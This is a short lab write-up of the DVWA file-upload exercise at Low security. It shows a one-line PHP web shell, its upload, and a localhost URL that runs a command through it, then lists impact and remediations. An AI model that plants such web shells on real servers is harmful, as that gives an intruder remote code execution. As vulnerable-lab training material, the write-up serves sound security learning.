# File Upload – Low Security (Remote Code Execution)

**Status:** Solved  
**Severity:** Critical  
**Category:** Unrestricted File Upload

## Description
The file upload feature on Low security allows uploading of arbitrary PHP files, which are then accessible and executable from the web root.

## Steps to Reproduce

1. Go to File Upload page.
2. Create a simple PHP web shell:
   echo '<?php system($_GET["cmd"]); ?>' > shell.php
3. Upload the file shell.php.
4. Access the uploaded file with a command:
   http://localhost:8080/hackable/uploads/shell.php?cmd=id

## Technical Analysis
On Low difficulty, the application performs almost no validation on the uploaded file (no proper extension check, no content verification, and the upload directory is web-accessible and allows PHP execution).

## Impact
- Full Remote Code Execution as the web server user (www-data).
- Complete server compromise is possible (reverse shell, reading sensitive files, lateral movement...).

## Remediation
- Use a strict allow-list of permitted file extensions.
- Validate file content (magic bytes), not only the extension.
- Store uploaded files outside the web root.
- Disable script execution in the upload directory.
- Rename uploaded files to random names.

## Evidence
- Screenshot: DVWA-06-File-Upload-Low-RCE.png
